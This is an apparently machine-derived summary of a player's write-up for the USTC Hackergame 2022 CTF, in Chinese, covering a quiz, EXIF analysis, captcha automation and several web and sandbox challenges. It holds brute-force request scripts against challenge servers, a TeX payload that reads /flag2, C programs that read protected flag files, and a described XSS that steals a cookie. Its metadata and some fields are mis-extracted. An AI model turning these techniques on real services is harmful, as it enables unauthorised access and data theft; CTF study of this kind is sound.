# wp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E70CB24AE1CF824`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/Misaka13514/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Misaka13514/wp.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

题目要求在所给时间内在四个方格中画出“2022”并提交识别结果。打开浏览器 DevTools 并尝试提交一次结果，可以看出： 识别数字的功能是通过一个前端加载的 TensorFlow 模型实现的。 限制时间的变量在const TIME_LIMITS = [2, 1, 0.1, 0];。（可以通过截断代理重写覆盖） 提交结果是通过一个GET请求实现的，参数result的值为识别结果。 所以可以直接通过修改GET请求的参数提交正确结果，修改浏览器地址栏、通过控制台、通过截断代理重写、使用curl等都可以完成签到。

## Concept

题目要求在所给时间内在四个方格中画出“2022”并提交识别结果。打开浏览器 DevTools 并尝试提交一次结果，可以看出： 识别数字的功能是通过一个前端加载的 TensorFlow 模型实现的。 限制时间的变量在const TIME_LIMITS = [2, 1, 0.1, 0];。（可以通过截断代理重写覆盖） 提交结果是通过一个GET请求实现的，参数result的值为识别结果。 所以可以直接通过修改GET请求的参数提交正确结果，修改浏览器地址栏、通过控制台、通过截断代理重写、使用curl等都可以完成签到。

## Objective

Reproduce the documented solution for wp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 猫咪问答喵
- VS Code 里的 flag
- HeiLang
- Xcaptcha

## Tools

curl, python, pwntools, strings, file, exiftool, cyberchef, git, sage

## Phases

### analysis: 猫咪问答喵

1. 中国科学技术大学 NEBULA 战队（USTC NEBULA）是于何时成立的喵？ 通过搜索，找到了这个结果喵。 成立于 2017 年 3 月 在赛前动员会和招新活动中好像也说过喵。 2. USTCLUG 于 2022 年 9 月承办的 SFD 活动中，第一个闪电演讲主题里，主讲人于 slides 中展示了一张在 GNOME Wayland 下使用 Wayland 后端会出现显示问题的 KDE 程序截图，请问这个 KDE 程序的名字是什么？ 通过搜索，可以找到当时的 slides喵。 答案是Kdenlive喵。 3. Firefox 浏览器能在 Windows 2000 下运行的最后一个大版本号是多少？ 不知道喵。既然是自然数，那就可以使用苏卡卡的 CC 攻击大法喵。 答案是12喵。 4. 在 Linux 内核 master 分支（torvalds/linux.git）下，找出首个修复 PwnKit（CVE-2021-4034）的 commit 的 hash 喵！ 在GitHub 上的 linux 镜像仓库中搜索CVE-2021-4034喵。 答案是dcd46d897adb70d6

```python
import requests
with open('token', 'r') as f:
    token = <REDACTED_SECRET>
s = requests.Session()
headers = {}  # 省略喵
host = 'http://{target_ip}:10002/'
s.get(host, headers=headers, params={'token': token})
for year in range(2000, 2023):
    for month in range(1, 13):
        for day in range(1, 32):
            month = str(month).zfill(2)
            day = str(day).zfill(2)
            print(f'{year}-{month}-{day}')
            data = {
                'q1': '2017-03',
                'q2': 'Kdenlive',
                'q3': '12',
                'q4': 'dcd46d897adb70d63e025f175a00a89797d31a43',
                'q5': 'sdf.org',
                'q6': f'{year}-{month}-{day}',
            }
            resp = s.post(host, data=data, headers=headers)
            if 'flag2' in resp.text:
                print(resp.text)
                exit()
```

### flag_recovery: VS Code 里的 flag

使用 VS Code 打开user目录，使用搜索（Ctrl+Shift+F）搜索flag{。或者使用命令：

```bash
grep --recursive --line-number --regexp '<REDACTED_FLAG>' user
user/.config/Code/User/History/2f23f721/DUGV.c:5:// <REDACTED_FLAG>
```

### analysis: HeiLang

根据题意：A[x | y | z] = t 等于 A[x] = t; A[y] = t; A[z] = t。 通过批量替换，使所有 HeiLang 语句调用这个函数。

```python
def heihei(hei_key, hei_val): # 元素赋值，一次不限个，嘿嘿！
    global a
    hei_key = map(int, hei_key.split(' | '))
    for k in hei_key:
        a[k] = hei_val
```

### analysis: Xcaptcha

通过这个验证码需要在 1 秒内计算三个加法。通过实验确定后端存在限时验证。 既然题目的验证码用于验证客户端是不是机器人在操作，那么使用机器人就能通过验证了。

```python
import requests
from lxml import etree

with open('token', 'r') as f:
    token = <REDACTED_SECRET>
s = requests.Session()
headers = {}  # 略
host = 'http://{target_ip}:10047/'
s.get(host, params={'token': token}, headers=headers)

resp = s.get(f'{host}xcaptcha', headers=headers)
e = etree.HTML(resp.text)
labels = e.xpath('//form/div/label')
questions = [x.text.replace(' 的结果是？', '') for x in labels]

data = {f'captcha{i+1}': None for i in range(3)}
for i, question in enumerate(questions):
    question = map(int, question.split('+'))
    data[f'captcha{i+1}'] = sum(question)

resp = s.post(f'{host}xcaptcha', headers=headers, data=data)
print(resp.text)
```

### analysis: 照片分析

1. 图片所包含的 EXIF 信息版本是多少？（如 2.1）。 2.31 2. 拍照使用手机的品牌是什么？ 小米 / 红米 3. 该图片被拍摄时相机的感光度（ISO）是多少？（整数数字，如 3200） 84 4. 照片拍摄日期是哪一天？（格式为年/月/日，如 2022/10/01。按拍摄地点当地日期计算。） 2022/05/14 5. 照片拍摄时是否使用了闪光灯？ 否

```bash
exiftool travel-photo-2.jpg | grep -E 'Exif Version |Make |Camera Model Name |ISO |Create Date |Flash '
Make                            : Xiaomi
Camera Model Name               : sm6115 (juice)
ISO                             : 84
Exif Version                    : 0231
Create Date                     : 2022:05:14 18:23:35
Flash                           : Off, Did not fire
Create Date                     : 2022:05:14 18:23:35.220027+09:00
```

### analysis: 社工入门

将照片放大后可以看到以下字样： 找到千叶海洋球场（ZOZO Marine Stadium 千葉マリンスタジアム），邮政编码 2610021 。大城市的 Google Earth 3D 数据好棒（ 通过刚才的sm6115 (juice)，找到手机可能是Xiaomi POCO M3 / Redmi 9T nfc / Redmi 9 Power / Redmi note 9 4G，分辨率 2340x1080。 在地图上可以看到附近的机场有羽はね田だ空港（HND/RJTT）和成なり田た空港（NRT/RJAA）。 由于地图信息上球场附近写着羽田，于是猜测是羽田空港起飞。接下来的航班信息找不到了。 ~~（我又没有会员）~~ 苏卡卡 CC 攻击大法，启动！（这是第三次了？？） 简单分析请求后，写出以下代码： 还好是国内航班，且航班号数字是三位。最终得到降落机场为HIJ，航班号为NH683。

```python
import requests
from base64 import urlsafe_b64encode
s = requests.Session()
host = "http://{target_ip}:10055/"
jp_airports = [] # 略
abroad_airports = [] # 略
for airport in jp_airports:
    for company in ['JL', 'NH', 'HD', 'BC']:
        for flight in range(1000):
            print(airport, f"{company}{flight}")
            query = f"1=2610021&2=2340x1080&3=HND&4={airport}&5={company}{flight}"
            query_base64 = urlsafe_b64encode(
                query.encode('utf-8')).decode('utf-8')
            resp = s.get(f"{host}{query_base64}.txt")
            if resp.status_code != 404:
                print(resp.text)
                exit()
```

**Expected:** WELCOME TO ZOZOMARINE STADIUM 頂点を、つかむ。 CHIBA LOTTE MARINES 2022

### analysis: 特殊字符混入

通过阅读 Reading files containing # characters 和 Read strings from file that contains the special character #，找到可以使用 TeX/catcode来控制 TeX 遇到特殊字符时的行为。 payload：

Documented artifact:
\newread\file
\openin\file=/flag2
\catcode`\#=11
\catcode`\_=11
\read\file to\line
\line
\closein\file

### flag_recovery: Flag 的痕迹

页面的 Revisions 被关闭了，但是查看特定 rev 还是可以使用的。 使用 苏卡卡 CC 攻击大法，通过找到特定 rev 来获取 flag。 找到 rev 有 [1665224447, 1665224461, 1665224470]，其中 1665224461 有 flag。 救救服务器！另一种解法是使用比较功能（do=diff），可以直接得到 Revisions...

```python
import requests
headers = {} # 略
s = requests.Session()
host = "http://{target_ip}:15004/"
for rev in range(1666396800, 1659244370, -1):
    print(rev)
    resp = s.get(f'{host}doku.php?rev={rev}',
                 headers=headers)
    if 'No such revision' not in resp.text:
        print(resp.text)
        exit()
```

### analysis: 无法 AC 的题目

阅读判题脚本后可以发现，静态数据的输入在data/static.in中，输出在data/static.out中。写一个 C 程序，读取data/static.out并输出就可以 AC 了。 动态数据因为读不到（为什么会变成这样呢？有了 0700 权限的动态输入，有了 0700 权限的动态输出，两份快乐的事情重合在一起；而这两份快乐，又给我带来更多的快乐。得到的，本该是……），不知道怎么 AC。

```c
#include 
#include 

int main() {
  FILE *fptr;
  char c;
  fptr = fopen("./data/static.out", "r");
  if (fptr == NULL) {
    printf("Cannot open file \n");
    exit(1);
  }
  c = fgetc(fptr);
  while (c != EOF) {
    printf("%c", c);
    c = fgetc(fptr);
  }
  fclose(fptr);
  return 0;
}
```

### analysis: 微积分计算小练习

打开练习网站，发现有 5 道微积分计算题。 ~~那么就先把它们都做出来吧~~ 代码使用 SageMath，题目要求四舍五入，保留一位小数，可以使用round函数。（不想做题可以跳过此部分） 成功获得了 100 分。 从微积分的世界返回到 CTF 的世界，调试网页并阅读后端源码发现： 成绩页面存在 XSS 漏洞。 成绩页面的姓名与分数在 URL param 的 result 中通过 base64 编码。（以及 URL Encode） 提交练习成绩的页面会使用 selenium 控制 Chrome，打开成绩页面处理成绩后输出。 flag 在后端 Chrome 的 cookie 中。 构造 payload 如下： 通过 base64 编码，URL Encode 后，修改 URL 并在提交练习成绩的页面提交，得到 flag。

```sage
from sage.symbolic.integration.integral import definite_integral    # 导入定积分函数
definite_integral(1/(x**2+1),x,0,1)                                 # 第一题
lim(sin(x)/x,x=0)                                                   # 第二题
definite_integral(e**(-2*x**2),x,-oo,oo)                            # 第三题
definite_integral(arcsin(1/10),x,0,1)                               # 第四题
derivative(cos(x)/sin(x),x)(x=114)                                  # 第五题
answers = [0.8, 1.0, 1.3, 0.1, -1.6]                                # 答案
```

### analysis: 微积分计算小练习 (command 2)

打开练习网站，发现有 5 道微积分计算题。 ~~那么就先把它们都做出来吧~~ 代码使用 SageMath，题目要求四舍五入，保留一位小数，可以使用round函数。（不想做题可以跳过此部分） 成功获得了 100 分。 从微积分的世界返回到 CTF 的世界，调试网页并阅读后端源码发现： 成绩页面存在 XSS 漏洞。 成绩页面的姓名与分数在 URL param 的 result 中通过 base64 编码。（以及 URL Encode） 提交练习成绩的页面会使用 selenium 控制 Chrome，打开成绩页面处理成绩后输出。 flag 在后端 Chrome 的 cookie 中。 构造 payload 如下： 通过 base64 编码，URL Encode 后，修改 URL 并在提交练习成绩的页面提交，得到 flag。

Documented artifact:
:

### flag_recovery: flag1

写一个 C 程序，读取/flag1并输出。使用x86_64-w64-mingw32-gcc编译并上传。 ~~原来可以读到的吗，震撼我一整年~~

```c
#include 
#include 

int main() {
  FILE *fptr;
  char c;
  fptr = fopen("/flag1", "r");
  if (fptr == NULL) {
    printf("Cannot open file \n");
    exit(1);
  }
  c = fgetc(fptr);
  while (c != EOF) {
    printf("%c", c);
    c = fgetc(fptr);
  }
  fclose(fptr);
  return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/Misaka13514/wp.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Misaka13514/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
